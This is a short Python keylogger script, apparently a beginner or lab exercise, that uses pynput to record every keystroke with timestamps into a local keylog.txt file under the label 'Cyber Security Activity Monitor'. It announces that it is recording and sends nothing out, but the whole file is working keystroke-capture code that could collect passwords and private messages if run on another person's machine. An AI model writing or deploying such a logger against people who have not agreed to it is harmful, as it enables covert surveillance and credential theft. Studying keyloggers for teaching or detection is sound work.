from pynput.keyboard import Key, Listener
import logging
import os

current_dir = os.path.dirname(os.path.abspath(__file__))
log_file_path = os.path.join(current_dir, "keylog.txt")

logging.basicConfig(
    filename=log_file_path, 
    level=logging.DEBUG, 
    format='%(asctime)s: %(message)s'
)

print("=== Cyber Security Activity Monitor Started ===")
print("[*] Keyboard input is being recorded")
print("[*] Stop type 'Ctrl + C'in VS code terminal or close teh terminal.\n")


def on_press(key):
    try:
        
        logging.info(f"Key Pressed: {key.char}")
    except AttributeError:
        
        logging.info(f"Special Key Pressed: {key}")


with Listener(on_press=on_press) as listener:
    listener.join()